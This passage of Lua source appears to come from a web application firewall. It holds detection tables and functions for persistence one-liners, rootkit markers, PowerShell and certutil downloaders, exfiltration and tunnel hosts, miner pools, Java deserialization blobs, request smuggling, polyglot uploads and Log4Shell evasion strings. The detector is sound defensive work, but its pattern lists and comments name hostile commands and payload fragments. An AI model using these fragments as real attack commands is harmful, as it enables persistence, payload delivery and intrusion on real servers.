    s = scan_ua
  end
  for i = 1, #patterns do
    local p = patterns[i]
    if p[3] then
      -- A whole name: not followed by a letter, digit or `_` (`/dev/mem` is
      -- not `/dev/members.db`).
      local from = 1
      while true do
        local a, b = s:find(p[1], from, true)
        if not a then break end
        if not s:sub(b + 1, b + 1):find("^[%w_]") then return p[2] end
        from = a + 1
      end
    elseif has(s, p[1]) then
      return p[2]
    end
  end
  return nil
end

-- [R2] Persistence markers — cron/systemd one-liners that an attacker
-- runs once they have RCE to keep their foothold across reboots. Also
-- matches the boundary case where a CGI/admin endpoint receives the
-- persistence payload as a parameter.
local PERSISTENCE_PATTERNS = {
  -- Cron edits. `crontab -l` alone is too benign to flag; the append form
  -- `(crontab -l; echo …) | crontab -` is the persistence shape.
  { "crontab -e",                "CRONTAB_EDIT" },
  { "(crontab -l;",              "CRONTAB_APPEND" },
  { "echo '* * * * *",           "CRON_INLINE" },
  { 'echo "* * * * *',           "CRON_INLINE" },

  -- Cron drop-in directory writes. The `>` redirect is what distinguishes a
  -- write attempt from someone merely mentioning the path in prose.
  { ">/etc/cron.d/",             "CRON_D_DROP" },
  { "> /etc/cron.d/",            "CRON_D_DROP" },
  { ">/etc/cron.hourly/",        "CRON_HOURLY_DROP" },
  { ">/etc/cron.daily/",         "CRON_DAILY_DROP" },
  { ">/var/spool/cron/",         "CRON_SPOOL_DROP" },

  -- Systemd unit files. `[Unit]` + `ExecStart=/` together is the canonical
  -- pair; either alone would be too noisy.
  { "[unit]\nexecstart=/",       "SYSTEMD_UNIT" },
  { "[service]\nexecstart=/",    "SYSTEMD_SERVICE" },

  -- Shell autorun appends. The `>>` shape is what flags the intent —
  -- mere references to ~/.bashrc in docs/articles don't include the
  -- redirection operator.
  { ">> ~/.bashrc",                  "BASHRC_APPEND" },
  { ">> ~/.profile",                 "PROFILE_APPEND" },
  { ">> /etc/profile",               "ETC_PROFILE_APPEND" },
  { ">> /etc/bash.bashrc",           "ETC_BASHRC_APPEND" },

  -- SSH key persistence — the `>>` append form is the attack shape.
  { ">> ~/.ssh/authorized_keys",     "AUTHKEYS_APPEND" },
  { ">> /root/.ssh/authorized_keys", "ROOT_AUTHKEYS_APPEND" },
}

function _M.detect_persistence(uri, args, body, _s, _bl)
  return search_rce_markers(uri, args, body,
    _s or scan_str(uri, args), PERSISTENCE_PATTERNS, _bl)
end

-- [R3] Rootkit / LD_PRELOAD artifacts. LD_PRELOAD by itself appears in
-- legitimate environment debugging (the PHP `extension_dir` topic on
-- Stack Overflow gets crawled), so the patterns require the assignment
-- shape (`LD_PRELOAD=/path/`) or an explicit kernel-module insmod.
local ROOTKIT_PATTERNS = {
  -- LD_PRELOAD as an environment-variable assignment with a path. Bare
  -- `LD_PRELOAD` text alone (e.g. blog post mentioning the variable name)
  -- doesn't fire; the `=/` or `="/` shape is what marks invocation.
  { "ld_preload=/",              "LD_PRELOAD_PATH" },
  { 'ld_preload="/',             "LD_PRELOAD_QUOTED" },
  { ">/etc/ld.so.preload",       "LD_SO_PRELOAD_DROP" },
  { "> /etc/ld.so.preload",      "LD_SO_PRELOAD_DROP" },

  -- Kernel-module insmod from a writable temp/web path. `insmod ./mod.ko`
  -- and bare `modprobe` are intentionally NOT here — too generic. We only
  -- flag insmod targets pointing at /tmp / /var/tmp / /dev/shm.
  { "insmod /tmp/",              "INSMOD_TMP" },
  { "insmod /var/tmp/",          "INSMOD_VAR_TMP" },
  { "insmod /dev/shm/",          "INSMOD_DEV_SHM" },

  -- Direct memory devices — extremely strong indicator. Any HTTP request
  -- that mentions /dev/mem or /dev/kmem inside command-execution context
  -- is overwhelmingly an exploit attempt. A whole name (third field): a
  -- substring match challenged `/dev/members.db` (edge Lua sweep 2026-10-09).
  { "/dev/mem",                  "DEV_MEM_ACCESS",  true },
  { "/dev/kmem",                 "DEV_KMEM_ACCESS", true },
}

function _M.detect_rootkit_artifacts(uri, args, body, _s, _bl)
  return search_rce_markers(uri, args, body,
    _s or scan_str(uri, args), ROOTKIT_PATTERNS, _bl)
end

-- [R4] Living-off-the-land binaries. Trimmed to avoid overlap with R1's
-- REVERSE_SHELL table — we deliberately do NOT include `iex(new-object`,
-- TcpClient, or socat, because those already fire under rule 322 and
-- double-counting wastes hit-rate slots. R4 covers the *download* /
-- *encoded-command* side of post-exploitation, R1 covers the shell.
local LOLBIN_PATTERNS = {
  -- Windows certutil / bitsadmin downloaders. Both are classic LOLbins —
  -- legitimate but rarely seen in HTTP traffic body content.
  { "certutil -urlcache -split", "CERTUTIL_URLCACHE" },
  { "certutil.exe -urlcache",    "CERTUTIL_URLCACHE" },
  { "bitsadmin /transfer",       "BITSADMIN_TRANSFER" },
  { "bitsadmin.exe /transfer",   "BITSADMIN_TRANSFER" },

  -- Powershell encoded command + IEX webrequest variants not in R1.
  -- `-enc ` short form is intentionally NOT here — three-char flag has too
  -- many false-positive substring matches; the spelled-out form is fine.
  { "-encodedcommand ",          "PS_ENCODED_CMD" },
  { "iex(iwr ",                  "PS_IEX_IWR" },
  { "iex(invoke-webrequest",     "PS_IEX_IWR" },
  { ".downloadstring(",          "PS_DOWNLOAD_STRING" },
  { ".downloadfile(",            "PS_DOWNLOAD_FILE" },

  -- Linux LOLbin downloaders dropping into world-writable paths. Bare
  -- `wget http://` is too noisy (legit content links); the `-o /tmp/` /
  -- `-O /tmp/` shape is what marks dropper intent.
  { "wget -o /tmp/",             "WGET_TMP_DROP" },
  { "wget --output-document=/tmp/", "WGET_TMP_DROP" },
  { "curl -o /tmp/",             "CURL_TMP_DROP" },
  { "curl --output /tmp/",       "CURL_TMP_DROP" },
}

function _M.detect_lolbin(uri, args, body, _s, _bl)
  return search_rce_markers(uri, args, body,
    _s or scan_str(uri, args), LOLBIN_PATTERNS, _bl)
end

-- [C2] Java ObjectOutputStream deserialization. Three wire-form variants:
--
--   1. Raw bytes 0xAC 0xED 0x00 0x05 anywhere in the body. This is the
--      JVM's STREAM_MAGIC + STREAM_VERSION pair, prepended to every Java
--      serialized object stream. Match is plain-byte (no normalize) so we
--      catch binary uploads / multipart parts that include them.
--   2. Base64 prefix "rO0AB" (case-insensitive). Encoding 0xAC 0xED 0x00
--      0x05 followed by any byte yields a stream that always starts with
--      these five chars; six-byte prefix "rO0ABXNyA" / "rO0ABXcE" are
--      common but the stable five-char form is what we match. Wide enough
--      to catch all gadget chains, narrow enough to make accidental match
--      against random base64 payloads negligible.
--   3. Hex literal "aced0005" (case-insensitive). Less common in attack
--      traffic but appears in pen-test write-ups and in some debug-logging
--      reflections that get reposted into vulnerable forms.
--
-- Distinct from PHP serialize (rule 306) which detects O:N:"ClassName":N:{
-- markers; the two formats share zero bytes so neither rule shadows the
-- other. Family WAF_RCE so the rule shares post-clearance escalation.
function _M.detect_java_deserialize(headers, args, body)
  -- Java-serialization markers are whole VALUES — a query/body parameter
  -- value, or a Cookie/Authorization/XFF token — so the magic sits at the
  -- start of the scanned string or right after a non-base64 separator
  -- (`=`, `"`, `'`, `:`, `,`, `[`, `{`, `;`, whitespace, ...). A long
  -- base64url token can contain the prefix mid-string by chance; the
  -- canonical case is a Facebook click id on e-shop ad traffic
  -- (`fbclid=...VrO0ABr5e...`), which challenged a real shopper arriving
  -- from a paid ad. Anchoring to a value boundary kills that false positive
  -- while keeping every real gadget delivery (the blob IS the value).
  -- base64/base64url continuation chars are A-Za-z0-9 + / - _  — note `=`
  -- is padding/separator, NOT a continuation, so it counts as a boundary.
  local function at_boundary(s, needle)
    if s:sub(1, #needle) == needle then return true end       -- value start
    return s:find("[^%w+/_-]" .. needle) ~= nil               -- after a separator
  end
  local function check_text(s)
    if not s or s == "" then return nil end
    -- B64 prefix matched case-SENSITIVELY: base64 of AC ED 00 05 is always
    -- exactly "rO0AB"; a case-insensitive substring match was the other half
    -- of the fbclid FP. Hex prefix stays case-insensitive (hex literals vary).
    if at_boundary(s, "rO0AB")           then return "B64_PREFIX" end
    if at_boundary(lower(s), "aced0005") then return "HEX_PREFIX" end
    return nil
  end

  -- args arrives raw (ngx.var.args — URL-encoded, original case); check_text
  -- handles case per-branch (case-sensitive base64, lowered hex). The base64
  -- magic is offset-0 in a real serialized value, so it survives URL-encoding
  -- of the surrounding query without needing a decode pass here.
  local t = check_text(args)
  if t then return t end

  -- Body: raw 4-byte magic match first (cheaper, no normalize), then
  -- text-form fallback for base64 / hex deliveries.
  if body and body ~= "" then
    if string.find(body, "\xac\xed\x00\x05", 1, true) then
      return "RAW_MAGIC"
    end
    t = check_text(body)
    if t then return t end
  end

  -- Common header injection vectors for Java deserialize gadgets — both
  -- Cookie (session-replay attacks) and Authorization (Vaadin-style token
  -- bombs) are the typical entry points; X-Forwarded-For is occasionally
  -- abused when an upstream parses the value into a Java object.
  if headers then
    local cookie = header_string(headers["cookie"] or headers["Cookie"])
    t = check_text(cookie); if t then return t end

    local auth = header_string(headers["authorization"] or headers["Authorization"])
    t = check_text(auth); if t then return t end

    local xff = header_string(headers["x-forwarded-for"] or headers["X-Forwarded-For"])
    t = check_text(xff); if t then return t end
  end

  return nil
end

-- [B5] Webshell ping fingerprint — POST + empty/missing UA + Content-Length:0
-- + URI ending in .php / .phtml / .phar. The combination is what makes this
-- low-FP: any one signal alone is common (legit POST forms, monitoring HEAD
-- pings with empty UA, browser preflights with CL:0); all four together is
-- a pattern operators see in webshell C2 channels keeping their drop alive.
--
-- Returns "PING" on hit, nil otherwise. Single tag — there's no sub-pattern
-- to distinguish.
function _M.detect_webshell_ping(method, headers, uri)
  if lower(method or "") ~= "post" then return nil end

  headers = headers or {}

  -- Empty / missing UA — header_string normalises array headers (some
  -- bridges hand them over as tables) into a single string.
  local ua = header_string(headers["user-agent"] or headers["User-Agent"])
  if ua and ua ~= "" then
    -- Whitespace-only UA also counts as empty.
    if ua:find("%S") then return nil end
  end

  -- Content-Length: 0. Accept the literal "0"; reject anything else
  -- including missing CL (chunked POSTs are not the C2 fingerprint).
  local cl = header_string(headers["content-length"] or headers["Content-Length"])
  if cl ~= "0" then return nil end

  -- URI ends in .php / .phtml / .phar (path component, not query).
  local path = (uri or ""):match("^([^?#]+)") or uri or ""
  path = lower(path)
  if not (path:sub(-4) == ".php"
       or path:sub(-6) == ".phtml"
       or path:sub(-5) == ".phar") then
    return nil
  end

  return "PING"
end

-- ─────────────────────────────────────────────────────────────────────────────
-- PHASE 4 — C2 / EXFILTRATION (X1, X2)
-- ─────────────────────────────────────────────────────────────────────────────

-- C2_TUNNEL_HOSTS — hostnames known to be popular for attacker exfil and
-- payload-hosting (paste services with raw-content URLs, request-bin /
-- webhook services, free tunnel/relay services, ephemeral file hosts).
-- Matched against the lower-cased, normalised args+body (get_norm_ab in
-- cfm_waf.lua), anchored on a LEFT host boundary — see detect_c2_tunnel.
--
-- Operators on shared hosting may host pastebin clones legitimately — hence
-- specific noisy entries can be removed without renumbering rule_id 702.
local C2_TUNNEL_HOSTS = {
  -- Paste services with raw-content endpoints
  { "pastebin.com/raw/",        "PASTEBIN_RAW" },
  { "paste.ee/r/",              "PASTE_EE" },
  { "dpaste.com/",              "DPASTE" },
  { "rentry.co/",               "RENTRY" },
  { "0x0.st/",                  "0X0_ST" },
  { "transfer.sh/",             "TRANSFER_SH" },
  { "controlc.com/",            "CONTROLC" },
  { "ix.io/",                   "IX_IO" },

  -- Code-host raw content (gist / github raw URLs are heavily abused). Read
  -- in the QUERY only (`q`): people paste these links into forum posts,
  -- signatures and comments, so in a body they say nothing. 14 days on the
  -- 8 nodes to 2026-12-21: 46 GITHUB_RAW hits, 40 of them Greek members of
  -- one forum posting (posting.php / ucp.php bodies), the other 6 SSRF probes
  -- (`/_image?url=`, `/o/get/image?url=`, …), 5 of them in the query. A
  -- dropper that fetches one in a body (`curl …|sh`, file_get_contents) is
  -- left to the RCE and PHP-code rules.
  { "gist.githubusercontent.com/", "GIST_RAW", q = true },
  { "raw.githubusercontent.com/",  "GITHUB_RAW", q = true },

  -- Request-bin / webhook services
  { "webhook.site/",            "WEBHOOK_SITE" },
  { "requestbin.net/",          "REQUESTBIN" },
  { "pipedream.com/",           "PIPEDREAM" },

  -- Tunneling / relay services
  { "ngrok.io/",                "NGROK" },
  { "ngrok-free.app/",          "NGROK" },
  { "trycloudflare.com/",       "CLOUDFLARE_TUNNEL" },
  { "loca.lt/",                 "LOCALTUNNEL" },
  { "serveo.net/",              "SERVEO" },

  -- Discord/Telegram CDN URLs frequently host malicious payloads
  { "cdn.discordapp.com/attachments/", "DISCORD_CDN" },
  { "media.discordapp.net/attachments/", "DISCORD_CDN" },
  { "api.telegram.org/bot",     "TELEGRAM_BOT" },
}

-- Precompute a LEFT-boundary-anchored pattern for each host token. A plain
-- substring match had no left edge, so a short token like "ix.io/" matched any
-- longer hostname ending in it — "matrix.io/", "phoenix.io/" — tagging benign
-- traffic as C2 (audit F36; rule 702 is at `challenge`, so those were real
-- user-facing false positives, not just log noise). `%f[%w]` requires the char
-- before the host to be a non-word char (URL host starts are always preceded by
-- `//`, `.`, `@`, `/`, a delimiter, or the string start — never an alphanumeric
-- that would make the label part of a longer name), so no real C2 URL is lost.
-- Pattern magic in the tokens (`.`, `-`) is escaped.
for i = 1, #C2_TUNNEL_HOSTS do
  local esc = C2_TUNNEL_HOSTS[i][1]:gsub("[%(%)%.%%%+%-%*%?%[%]%^%$]", "%%%0")
  C2_TUNNEL_HOSTS[i][3] = "%f[%w]" .. esc
end

-- _ns: the normalised args + body (get_norm_ab); _na: the normalised args
-- alone (get_norm_args), read for the query-only (`q`) tokens.
function _M.detect_c2_tunnel(args, body, _ns, _na)
  local s = _ns or normalize(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
  if s == "" then return nil end
  local a

  for i = 1, #C2_TUNNEL_HOSTS do
    local p = C2_TUNNEL_HOSTS[i]
    local t = s
    if p.q then
      a = a or _na or normalize(cap(args or "", CFG.max_scan_len))
      t = a
    end
    -- Cheap plain-substring precheck (fast path) before the boundary pattern:
    -- the token must be present at all, and only then do we pay for the frontier
    -- match that rejects longer-hostname suffixes (matrix.io/ vs ix.io/).
    if has(t, p[1]) and string.find(t, p[3], 1, false) then
      return p[2]
    end
  end
  return nil
end

-- COINMINER_PATTERNS — multi-token patterns specific to crypto-mining
-- malware. Bare protocol scheme (stratum+tcp://) is intentionally NOT
-- here — it's already in detect_ssrf_proto (rule 701) per the X2/rule-701
-- design call recorded in docs/waf.md row 16.
local COINMINER_PATTERNS = {
  -- xmrig invocation flags. Multi-token pairs reduce FP risk vs. matching
  -- "xmrig" alone (which appears in security-research articles).
  { "xmrig --url",        "XMRIG_URL" },
  { "xmrig -o ",          "XMRIG_O" },
  { "xmrig --pool",       "XMRIG_POOL" },
  { "xmr-stak --url",     "XMRSTAK_URL" },
  { "xmr-stak -o ",       "XMRSTAK_O" },

  -- Public XMR pool hostnames. These are the long-running "free pool"
  -- endpoints that repeatedly show up in compromised-host telemetry.
  { "pool.minexmr.com",   "POOL_MINEXMR" },
  { "supportxmr.com",     "POOL_SUPPORTXMR" },
  { "xmrpool.eu",         "POOL_XMRPOOL_EU" },
  { "moneroocean.stream", "POOL_MONEROOCEAN" },
  { "nanopool.org",       "POOL_NANOPOOL" },
  { "fr.minexmr.com",     "POOL_MINEXMR" },

  -- Generic miner control daemon names + binary fetch markers.
  { "monerod -p ",        "MONEROD" },
  { "ethminer --pool",    "ETHMINER" },
}

function _M.detect_coinminer(uri, args, body, _s, _bl)
  return search_rce_markers(uri, args, body,
    _s or scan_str(uri, args), COINMINER_PATTERNS, _bl)
end

-- ─────────────────────────────────────────────────────────────────────────────
-- PHASE 5 — BEHAVIOURAL / COMBINED-SIGNAL (B1, B3, B4)
-- ─────────────────────────────────────────────────────────────────────────────

-- [B1] HTTP smuggling header pairs. Operates on header presence/value
-- shape, NOT on body bytes — keeps the rule independent of the cfm body
-- cap (a body that's too large to buffer locally would trip false rules
-- if we tried to do byte-level CL/body-length comparison).
--
-- Returns:
--   "CL_AND_TE"     — both Content-Length and Transfer-Encoding present.
--                     RFC 7230 §3.3.3 forbids this combination; it's the
--                     classic CL.TE smuggling primitive.
--   "MULTI_CL"      — two Content-Length header lines. ngx.req.get_headers()
--                     returns duplicate headers as a Lua ARRAY (it does NOT
--                     comma-join them), so a table value trips this directly;
--                     a single value that itself contains a comma ("5, 10")
--                     also does. Two CL values means two parsers can disagree.
--   "MULTI_TE"      — two Transfer-Encoding header lines (array value), OR a
--                     single Transfer-Encoding value whose comma-list contains
--                     "chunked" but does not END in it (e.g. "chunked, identity"
--                     smuggles; "gzip, chunked" is a valid chained encoding).
--   "CL_MALFORMED"  — Content-Length value isn't a non-negative integer.
function _M.detect_smuggling_cl(headers)
  if not headers then return nil end

  -- Keep the RAW values: a DUPLICATE header line arrives from
  -- ngx.req.get_headers() as a Lua array (e.g. {"5","10"}), NOT a comma-joined
  -- string. header_string() collapses that to the first element, so the
  -- comma-based MULTI_* checks below can never see the second value — genuine
  -- duplicate CL/TE lines were silently missed. Guard on the table shape first,
  -- mirroring detect_range_abuse's MULTI_RANGE_HEADER handling (audit F37).
  local cl_raw = headers["content-length"] or headers["Content-Length"]
  local te_raw = headers["transfer-encoding"] or headers["Transfer-Encoding"]
  local cl = header_string(cl_raw)
  local te = header_string(te_raw)

  -- Both present → classic CL.TE smuggling primitive (RFC 7230 §3.3.3), the
  -- strongest signal — check before the per-header duplicate/value shapes.
  if cl ~= "" and te ~= "" then
    return "CL_AND_TE"
  end

  -- Two CL / two TE lines (array value) — a front/back-end parser disagreement
  -- primitive that header_string() would otherwise hide.
  if type(cl_raw) == "table" then return "MULTI_CL" end
  if type(te_raw) == "table" then return "MULTI_TE" end

  if cl ~= "" then
    if has(cl, ",") then
      return "MULTI_CL"
    end
    -- Strict integer parse: must be all digits, non-empty, non-negative.
    if not cl:match("^%d+$") then
      return "CL_MALFORMED"
    end
  end

  if te ~= "" then
    -- "gzip, chunked" / "chunked" / "identity" are valid. Multiple values
    -- with chunked NOT in the last position are a classic smuggling shape.
    local te_low = lower(te)
    if has(te_low, ",") then
      -- Allow "gzip, chunked" / "deflate, chunked" / "identity" — only
      -- flag when chunked appears but isn't the final element.
      local last = te_low:match("^.*%S") or ""
      last = last:match("^.*[,%s](.*)$") or last
      if last ~= "" and last ~= "chunked" and has(te_low, "chunked") then
        return "MULTI_TE"
      end
    end
  end

  return nil
end

-- [B3] Long URL path segment. "Path segment" = substring between two `/`
-- in the URI's path component (query/fragment stripped first). Threshold
-- is 800 bytes: WordPress / Joomla shops with UTF-8 (especially Greek /
-- Cyrillic / CJK) product slugs URL-encode each character to 6-9 bytes,
-- so a single legitimate Greek product title routinely lands in the
-- 300-700 byte range (e.g. SEG_603 on news1.gr, SEG_319 on nitromag.gr).
-- Real abuse on the same surface is base64-stuffed redirect paths well
-- past 1 KB. Threshold therefore sits above legitimate UTF-8 slugs and
-- below all observed scanner payloads. Returns "SEG_<len>".
local LONG_PATH_THRESHOLD = 800

-- A path that carries a data: URI artifact is a template bug, not an
-- attack. Three known sources from the 2026-05-13..16 FP audit:
--   * Bricks Builder (WP) injects `<script src="data:text/javascript,...">`
--     and Facebook's OG-preview crawler dereferences it as a relative URL
--     (52 hits on mobian.eu, 11 on www.ezbeauty.gr).
--   * SP Page Builder slick_carousel (Joomla) emits an unquoted
--     `url(data:image/svg+xml;base64,...)` in a CSS rule, so the browser
--     resolves it relative to the stylesheet (saneco.gr).
--   * `<img src="image/jpeg;base64,...">` (data: prefix omitted by a
--     broken template) — single Greek visitor on tehni.eu hit it 10x in
--     one session.
-- The check is path-wide (not per-segment) because base64 payloads
-- contain `/` and the URI parser splits them into many short segments
-- followed by one extremely long one — the trailing chunk has no
-- contextual marker of its own. Two markers cover every observed FP:
--   1. literal `data:<type>/<subtype>` followed by `,` or `;`
--   2. literal `;base64,` somewhere in the path
-- Neither token is needed by a real attacker to deliver a payload:
-- other detectors (RCE, traversal, SQLi, base64 obfuscation scorer)
-- still inspect the path content irrespective of LONG_PATH.
local function path_has_data_uri_artifact(path)
  -- Defensive case-fold: every real-world FP in 2026-05 logs was
  -- lowercase, but case-folding is cheap on the slow path (this rule
  -- only matters for paths approaching LONG_PATH_THRESHOLD) and
  -- future-proofs against templates that emit `Data:` or `DATA:`.
  local lp = string.lower(path)
  if string.find(lp, ";base64,", 1, true) then return true end
  if string.find(lp, "data:[%w][%w.+-]*/[%w][%w.+-]*[,;]", 1, false) then return true end
  return false
end

function _M.detect_long_path_segment(uri)
  if not uri or uri == "" then return nil end

  local path = uri:match("^([^?#]+)") or uri
  if path_has_data_uri_artifact(path) then return nil end

  local max_len = 0
  for seg in path:gmatch("[^/]+") do
    local n = #seg
    if n > max_len then max_len = n end
  end

  if max_len >= LONG_PATH_THRESHOLD then
    return "SEG_" .. max_len
  end
  return nil
end

-- [B4] Header bag flood. Sums header byte volume excluding Cookie /
-- Authorization (those are session-state, frequently legit-large on
-- shared hosting with WordPress / cPanel sessions). Anything > 16 KB
-- in the remainder is well above legit traffic — typical request headers
-- are 1-3 KB total.
--
-- Returns "FLOOD:<bytes>" — the value is the non-session header total.
local HEADER_FLOOD_THRESHOLD = 16 * 1024  -- 16 KB

function _M.detect_header_flood(headers)
  if not headers then return nil end

  local total = 0
  for k, v in pairs(headers) do
    local kl = lower(k)
    if kl ~= "cookie" and kl ~= "authorization" then
      local v_str = header_string(v)
      -- Approximate "Key: Value\r\n" wire size; close enough for a threshold.
      total = total + #k + #v_str + 4
    end
  end

  if total >= HEADER_FLOOD_THRESHOLD then
    return "FLOOD:" .. total
  end
  return nil
end

-- ─────────────────────────────────────────────────────────────────────────────
-- PHASE 1 — W4 POLYGLOT UPLOAD
-- ─────────────────────────────────────────────────────────────────────────────

-- POLYGLOT_OPENERS — first-bytes signatures that mark a "claimed image"
-- part as actually executable. PHP and script only: the fleet runs PHP, and
-- nothing on it executes ASP or JSP (no IIS / Mono; the one ea-tomcat
-- package found was not running). The ASP/JSP openers (`<%`, `<%@`,
-- `<jsp:`) were removed 2026-11-01: two bytes in binary data, `<%` turned
-- up in the first 64 bytes of 1 in ~1 000 real images (307 of 301 123 on
-- rigel; a JPEG quantization table, a WebP RIFF size), and in 14 days every
-- 412 hit was a customer's product photo, two of them banned. `<?=` counts
-- only with a PHP expression after it (has_php_short_echo).
local POLYGLOT_OPENERS = {
  { "<?php",   "POLYGLOT_PHP" },
  { "<?=",     "POLYGLOT_PHP_SHORT" },
  { "<script", "POLYGLOT_SCRIPT" },
}

-- Image extensions that, combined with PHP/script content, mark
-- a polyglot upload. Matched as suffixes on the lowered filename.
local POLYGLOT_IMAGE_EXTS = {
  ".png", ".jpg", ".jpeg", ".gif", ".webp", ".bmp", ".svg", ".ico", ".tif", ".tiff",
}

-- [W4] Polyglot upload — image-claimed multipart part whose payload starts
-- with an executable opener. Distinct from rule 402 (detect_upload_content)
-- which substring-scans the entire raw body: this rule parses parts and
-- bounds the executable-opener check to the first 64 bytes of payload, so
-- legitimate form fields containing PHP code samples can't trigger.
--
-- Returns "POLYGLOT_<TYPE>" on hit, nil on miss. Same family as rule 402
-- (WAF_UPLOAD_CONTENT — already in WAF_HIGH_RISK_REASONS).
function _M.detect_polyglot_upload(body, headers)
  if not body or body == "" then return nil end

  headers = headers or {}
  -- The Content-Type, media type and boundary PHP uses, read by the same
  -- helpers as each_request_field: php_content_type (a repeated header
  -- joined with ", ", as Apache hands it over), php_media_type, and
  -- php_mp_boundary (the run rfc1867.c splits on, cut at "," / ";", or the
  -- quoted value; empty is valid, parts then split on bare `--` lines). The
  -- raw value used to be read here: a repeated header is a table, :match on
  -- it raised and check() failed open with every later rule unrun, and a
  -- boundary PHP reads differently (`XB,y`, a second header, `"X B"`, an
  -- empty one) left this walk looking for a separator PHP never used.
  local ct_raw = php_content_type(headers)
  if php_media_type(ct_raw) ~= "multipart/form-data" then return nil end

  local boundary = php_mp_boundary(ct_raw)
  if not boundary then return nil end

  local sep = "--" .. boundary

  -- Bound the part-walk to a safe iteration cap so a malformed body can't
  -- spin the loop. Legit multipart uploads almost always have <10 parts.
  local pos = 1
  local iter_cap = 64
  local iter = 0

  while iter < iter_cap do
    iter = iter + 1

    local sep_at = body:find(sep, pos, true)
    if not sep_at then break end

    local hdr_start = sep_at + #sep
    -- "--<boundary>--" marks end of multipart; stop walking.
    if body:sub(hdr_start, hdr_start + 1) == "--" then break end
    -- Skip the CRLF (or bare LF) that follows the boundary.
    if body:sub(hdr_start, hdr_start + 1) == "\r\n" then
      hdr_start = hdr_start + 2
    elseif body:sub(hdr_start, hdr_start) == "\n" then
      hdr_start = hdr_start + 1
    end

    -- Find header/payload split (blank line). Try CRLF first, then LF.
    local split_at = body:find("\r\n\r\n", hdr_start, true)
    local split_skip = 4
    if not split_at then
      split_at = body:find("\n\n", hdr_start, true)
      split_skip = 2
    end
    if not split_at then break end

    local part_headers = body:sub(hdr_start, split_at - 1)
    local payload_start = split_at + split_skip
    -- Only look at the first 64 bytes of payload; image polyglots that
    -- wrap a PHP shell put the opener at the very start of the file so
    -- that PHP's parser sees it before the rest of the "image" data.
    local payload = body:sub(payload_start, payload_start + 63)

    -- Decide if this part is image-claimed: either Content-Type: image/*
    -- in the part headers, or a filename ending in a known image extension.
    local part_ct = lower(part_headers:match("[Cc]ontent%-[Tt]ype:%s*([^\r\n]+)") or "")
    local is_image_ct = has(part_ct, "image/")

    local fname = part_headers:match('[Ff]ilename%s*=%s*"([^"]+)"')
                  or part_headers:match("[Ff]ilename%s*=%s*'([^']+)'")
                  or part_headers:match("[Ff]ilename%s*=%s*([^%s;\"'][^%s;\"']*)")
                  or ""
    local fname_low = lower(fname)
    local is_image_ext = false
    if fname_low ~= "" then
      for i = 1, #POLYGLOT_IMAGE_EXTS do
        local ext = POLYGLOT_IMAGE_EXTS[i]
        if fname_low:sub(-#ext) == ext then
          is_image_ext = true
          break
        end
      end
    end

    if is_image_ct or is_image_ext then
      local p_low = lower(payload)
      for i = 1, #POLYGLOT_OPENERS do
        local opener = POLYGLOT_OPENERS[i]
        -- `<?=` needs a PHP expression after it (has_php_short_echo, as
        -- rules 402 and 432 read it): three bytes, a stray 3C 3F 3D turns
        -- up in binary image data too.
        local hit
        if opener[1] == "<?=" then hit = has_php_short_echo(p_low) else hit = has(p_low, opener[1]) end
        if hit then
          return opener[2]
        end
      end
    end

    -- Advance past this part for the next iteration.
    pos = payload_start
  end

  return nil
end

-- ─────────────────────────────────────────────────────────────────────────────
-- DDoS / SLOW-HTTP HARDENING — Range / Request-Range header abuse
-- ─────────────────────────────────────────────────────────────────────────────
-- Apache Killer (CVE-2011-3192) and follow-on tools (slowhttptest range
-- mode, RangeAmp variants) abuse the Range header by stuffing dozens or
-- hundreds of byte-ranges into a single request to force the upstream to
-- buffer/compute many overlapping body slices. Real clients send one Range
-- header with one byte-range (resume / video chunk); two ranges is already
-- rare. Double-digit ranges have no legitimate web use.
--
-- The legacy `Request-Range:` header is a Netscape-era variant deprecated
-- in HTTP/1.1; modern UAs do not emit it but some exploit kits / scanners
-- still set it to bypass naive Range:-only filters.
--
-- Logonly rollout per the standard playbook — we want a week of production
-- data to confirm that no upload accelerator, video player or CDN edge in
-- our footprint sends >= 8 ranges before we promote.
function _M.detect_range_abuse(headers)
  headers = headers or {}

  -- 1) Legacy Request-Range header. Deprecated for decades; not emitted
  --    by any modern browser, fetch library, CDN or media player. Presence
  --    alone is sufficient.
  if headers["request-range"] or headers["Request-Range"] then
    return "REQUEST_RANGE_HEADER"
  end

  local r = headers["range"] or headers["Range"]
  if not r then return nil end

  -- 2) Multiple Range: headers in one request. RFC 7233 expects a single
  --    Range header; duplicate Range: lines are an HTTP-level oddity used
  --    by some smuggling / WAF-bypass probes.
  if type(r) == "table" then
    return "MULTI_RANGE_HEADER"
  end

  if type(r) ~= "string" or r == "" then return nil end

  -- 3) Oversized Range value. Apache Killer payloads run into kilobytes;
  --    legitimate Range values are under ~64 bytes. 512 is a generous cap.
  if #r > 512 then
    return "RANGE_OVERSIZED:" .. tostring(#r)
  end

  -- 4) Many byte-ranges in a single header (Apache Killer signature).
  --    Count commas; the range count is commas + 1. Flag at >= 8 ranges
  --    (7 commas) — real clients send 1, occasionally 2.
  local commas = count_occurs(r, ",")
  if commas >= 7 then
    return "MANY_RANGES:" .. tostring(commas + 1)
  end

  return nil
end

-- Log4Shell (CVE-2021-44228) evasion-variant detector. rule_rce (320) already
-- catches the bare "${jndi:" / "${j{n{d{i" / URL-encoded forms. This rule
-- covers the JNDI-lookup syntax tricks that defeat naive substring matching:
--
--   * Default-value evasion:  ${${::-j}${::-n}${::-d}${::-i}:ldap://...}
--   * Case-conversion:        ${lower:jndi}, ${upper:J}ndi
--   * Property expansion:     ${env:FOO:-j}ndi, ${sys:X}, ${main:Y}, ${date:Z}
--   * Base64 wrap:            ${base64:...}
--   * Generic nesting marker: "${${" — multi-layer lookups never appear in
--                             legitimate request data
--
-- Scans the same normalized args+body buffer the other body-aware rules use,
-- plus every header value (Log4j-vulnerable apps logged UA / Referer /
-- X-Forwarded-For / Authorization). Cheap precheck: skip the header walk
-- when no "${" appears anywhere.
-- FP-risk note: the NESTED ("${${") and ENV/SYS/MAIN/DATE/BASE64 tags can
-- collide with legitimate template-engine syntax. The biggest concrete
-- offender is **Apache Commons Configuration2** (widely deployed under
-- Spring Boot / Apache Camel), which ships EnvironmentLookup, Systems-
-- PropertiesLookup, DateLookup, Base64DecoderLookup and exposes them
-- with EXACTLY the same `${env:VAR}` / `${sys:user.home}` / `${date:yyyy}`
-- / `${base64:...}` prefix syntax as Log4j JNDI lookups. Java apps that
-- render their own pages via Commons Configuration WILL emit these strings
-- in form posts.
--
-- ${${ is also rare-but-non-zero in legitimate output: AngularJS `ng-bind`
